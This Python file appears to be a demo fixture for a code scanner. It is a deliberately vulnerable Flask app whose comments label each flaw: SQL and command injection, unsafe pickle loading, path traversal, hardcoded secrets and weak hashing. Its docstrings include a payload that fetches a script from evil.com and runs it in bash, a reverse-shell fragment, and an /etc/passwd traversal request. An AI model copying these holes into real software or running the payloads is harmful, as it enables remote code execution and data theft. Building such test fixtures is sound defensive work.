"""
ButterFence Demo — Intentionally Vulnerable Python Application: leaky-app.py
Simulates a real-world Flask/Boto3 app with classic OWASP Top-10 vulnerabilities.
Upload to POST /api/scan/all or POST /api/cli/scan to see ButterFence findings.
DO NOT deploy this code in production.

Expected findings:
  CRITICAL  — SQL injection (string f-string in cursor.execute)
  CRITICAL  — Hardcoded AWS access key + secret (AKIA...)
  CRITICAL  — Command injection via shell=True + user input
  CRITICAL  — Deserialisation of untrusted data (pickle.loads)
  HIGH      — Hardcoded JWT secret + weak HS256 algorithm
  HIGH      — MD5 password hashing (not collision-resistant for passwords)
  HIGH      — Arbitrary file read (path traversal in /files endpoint)
  HIGH      — Debug mode True in Flask production app
  HIGH      — CORS wildcard via allow_origins=*
  MEDIUM    — No rate limiting on /login
  MEDIUM    — Logging of secrets / passwords
  LOW       — print() used instead of logger
"""

# ─── Standard / third-party imports ──────────────────────────────────────────
import os
import subprocess
import pickle
import hashlib
import sqlite3
import base64

from flask import Flask, request, jsonify
import boto3
import jwt

# ─── FINDING 1 (CRITICAL): Hardcoded AWS credentials ─────────────────────────
AWS_ACCESS_KEY_ID     = "AKIAIOSFODNN7EXAMPLE"   # CRITICAL: hardcoded access key
AWS_SECRET_ACCESS_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"  # CRITICAL

s3_client = boto3.client(
    "s3",
    aws_access_key_id=AWS_ACCESS_KEY_ID,
    aws_secret_access_key=AWS_SECRET_ACCESS_KEY,
    region_name="us-east-1",
)

# ─── FINDING 2 (HIGH): Hardcoded JWT secret + weak algorithm ─────────────────
JWT_SECRET    = "supersecret123"          # HIGH: hardcoded secret
JWT_ALGORITHM = "HS256"                   # acceptable but secret must be strong

# ─── FINDING 3 (HIGH): Debug mode on Flask in production ─────────────────────
app = Flask(__name__)
app.config["DEBUG"] = True                # HIGH: debug=True leaks stack traces

# ─── Database helpers ─────────────────────────────────────────────────────────
DB_PATH = os.environ.get("DB_PATH", "./users.db")


def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    db = get_db()
    db.execute(
        "CREATE TABLE IF NOT EXISTS users "
        "(id INTEGER PRIMARY KEY, username TEXT, password_hash TEXT, role TEXT)"
    )
    db.commit()

# ─── FINDING 4 (HIGH): MD5 password hashing ──────────────────────────────────
def hash_password(password: str) -> str:
    """Hash a password using MD5 — HIGH: MD5 is broken for passwords."""
    return hashlib.md5(password.encode()).hexdigest()    # HIGH: use bcrypt

# ─── FINDING 5 (MEDIUM): Logging secrets ─────────────────────────────────────
def log_login_attempt(username: str, password: str):
    """Log auth attempts — MEDIUM: password is logged in plaintext."""
    print(f"[AUTH] login: user={username} pass={password}")  # LOW: print + MEDIUM: logs secret


# ─── Route: POST /login — FINDING 6 (CRITICAL): SQL injection ────────────────
@app.route("/login", methods=["POST"])
def login():
    data = request.get_json(force=True)
    username = data.get("username", "")
    password  = data.get("password", "")

    log_login_attempt(username, password)  # MEDIUM: logs password

    db = get_db()
    # CRITICAL: f-string SQL injection — attacker can pass: username = "' OR '1'='1"
    query = f"SELECT * FROM users WHERE username='{username}' AND password_hash='{hash_password(password)}'"
    user = db.execute(query).fetchone()    # CRITICAL: SQL injection

    if not user:
        return jsonify({"error": "Invalid credentials"}), 401

    token = jwt.encode(
        {"sub": username, "role": user["role"]},
        JWT_SECRET,                        # HIGH: hardcoded secret
        algorithm=JWT_ALGORITHM,
    )
    return jsonify({"token": token})


# ─── Route: GET /files — FINDING 7 (HIGH): Path traversal ───────────────────
@app.route("/files")
def serve_file():
    """
    HIGH: Arbitrary file read — user-controlled 'path' parameter is not sanitised.
    Attacker: GET /files?path=../../../../etc/passwd
    """
    path = request.args.get("path", "")
    full_path = os.path.join("/var/app/data", path)   # HIGH: path traversal
    try:
        with open(full_path) as f:                    # HIGH: arbitrary file read
            return f.read(), 200, {"Content-Type": "text/plain"}
    except FileNotFoundError:
        return "Not found", 404


# ─── Route: POST /exec — FINDING 8 (CRITICAL): Command injection ─────────────
@app.route("/exec", methods=["POST"])
def run_command():
    """
    CRITICAL: shell=True + unvalidated user input = RCE.
    Attacker: POST /exec {"cmd": "whoami; curl http://evil.com/shell.sh | bash"}
    """
    cmd = request.get_json(force=True).get("cmd", "")
    result = subprocess.check_output(cmd, shell=True)  # CRITICAL: command injection
    return jsonify({"output": result.decode()})


# ─── Route: POST /deserialize — FINDING 9 (CRITICAL): Pickle deserialization ─
@app.route("/deserialize", methods=["POST"])
def deserialize():
    """
    CRITICAL: pickle.loads on attacker-controlled data = arbitrary code execution.
    Attacker: encode a pickle payload that executes os.system("bash -i >& /dev/tcp/...")
    """
    raw = request.get_data()
    obj = pickle.loads(raw)                            # CRITICAL: insecure deserialization
    return jsonify({"result": str(obj)})


# ─── Route: GET /admin — FINDING 10 (HIGH): Broken access control ────────────
@app.route("/admin")
def admin_panel():
    """
    HIGH: JWT is verified but the role claim is taken at face value from the token
    without checking it against the database — privilege escalation by forging role.
    """
    auth_header = request.headers.get("Authorization", "")
    if not auth_header.startswith("Bearer "):
        return jsonify({"error": "Unauthorized"}), 401

    token = auth_header[7:]
    try:
        payload = jwt.decode(token, JWT_SECRET, algorithms=[JWT_ALGORITHM])
    except jwt.InvalidTokenError:
        return jsonify({"error": "Invalid token"}), 401

    # HIGH: role comes from the JWT payload — attacker can craft token with role=admin
    if payload.get("role") != "admin":
        return jsonify({"error": "Forbidden"}), 403

    return jsonify({"secret": "admin_dashboard_data"})


# ─── Route: GET /s3 — FINDING 11 (HIGH): S3 public bucket listing ────────────
@app.route("/s3")
def list_s3():
    """
    HIGH: Lists ALL objects in a bucket specified by the caller — SSRF / data exfiltration.
    Caller controls the bucket name → can enumerate attacker-owned buckets.
    """
    bucket = request.args.get("bucket", "")
    objs = s3_client.list_objects_v2(Bucket=bucket)  # HIGH: user-controlled bucket name
    keys = [o["Key"] for o in objs.get("Contents", [])]
    return jsonify({"keys": keys})


# ─── FINDING 12 (HIGH): CORS wildcard ────────────────────────────────────────
@app.after_request
def add_cors_headers(response):
    """HIGH: CORS wildcard allows any origin to make credentialed cross-site requests."""
    response.headers["Access-Control-Allow-Origin"]  = "*"       # HIGH: CORS wildcard
    response.headers["Access-Control-Allow-Headers"] = "*"
    response.headers["Access-Control-Allow-Methods"] = "*"
    return response


# ─── FINDING 13 (MEDIUM): No HTTPS / Security headers ────────────────────────
@app.after_request
def missing_security_headers(response):
    """
    MEDIUM: No security headers set.
    Missing: Strict-Transport-Security, X-Content-Type-Options, CSP, X-Frame-Options.
    """
    # These headers are intentionally absent for the demo
    return response


# ─── Entry point ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    init_db()
    # FINDING 14 (HIGH): Running on 0.0.0.0 with debug=True in production
    app.run(host="0.0.0.0", port=5000, debug=True)   # HIGH: exposes debugger externally
